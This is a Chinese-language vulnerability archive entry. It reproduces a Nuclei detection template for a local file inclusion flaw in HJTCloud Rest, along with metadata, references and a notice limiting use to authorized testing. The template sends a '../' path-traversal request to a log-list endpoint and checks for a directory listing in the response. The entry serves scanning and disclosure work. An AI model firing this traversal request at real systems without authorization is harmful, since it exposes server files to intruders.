---
title: 'hjtcloud-rest-arbitrary-file-read: HJTcloud - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: HJTCloud Rest
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hjtcloud-rest-arbitrary-file-read.yaml
biupoc_url: https://poc.biu.life/ti/I3YY5Aau6UztAAGXEBvAPRC1l8AVV2uBD-eyUDLlfBaWPxMisAdXIANYxPtW16BY1V1fMInraYucL0Ns7ZCNy-6z17pAmbgPCBQRr10t7AtDefbz
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/hjtcloud-rest-arbitrary-file-read.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.3.2
- https://github.com/H4K6/Goby-POC/blob/main/Huijietong_cloud_video_fileDow...Huijietong_cloud_video_fileDownload_File_read.go
- https://github.com/projectdiscovery/nuclei-templates
- https://www.ddosi.org/one-fox-v5/
---

# hjtcloud-rest-arbitrary-file-read: HJTcloud - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/I3YY5Aau6UztAAGXEBvAPRC1l8AVV2uBD-eyUDLlfBaWPxMisAdXIANYxPtW16BY1V1fMInraYucL0Ns7ZCNy-6z17pAmbgPCBQRr10t7AtDefbz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：HJTCloud Rest
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HJTcloud is vulnerable to local file inclusion.

## PoC

```yaml
id: hjtcloud-rest-arbitrary-file-read

info:
  name: HJTcloud - Local File Inclusion
  author: pikpikcu
  severity: high
  description: HJTcloud is vulnerable to local file inclusion.
  reference:
    - https://mp.weixin.qq.com/s/w2pkj5ADN7b5uxe-wmfGbw
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: hjtcloud,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/him/api/rest/V1.0/system/log/list?filePath=../"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"name":'
          - '"length":'
          - '"filePath":'
          - '"list":'
        condition: and
        part: body

      - type: word
        words:
          - "application/json"
        part: header

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100e38adb735a4854889109b51f99fb8c5ff3bfd09b38df8ed08221554a12a28e16022100817b51c35e3c5fb7a9a07bb1a74f5dcfecd1c0bf0e99088e5e8c8f450148228c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hjtcloud-rest-arbitrary-file-read-hjtcloud-local-file-inclusion.yaml`](../../pocs/2025/2025_hjtcloud-rest-arbitrary-file-read-hjtcloud-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hjtcloud-rest-arbitrary-file-read.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/vulnerabilities/other/hjtcloud-rest-arbitrary-file-read.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.3.2
- https://github.com/H4K6/Goby-POC/blob/main/Huijietong_cloud_video_fileDow...Huijietong_cloud_video_fileDownload_File_read.go
- https://github.com/projectdiscovery/nuclei-templates
- https://www.ddosi.org/one-fox-v5/
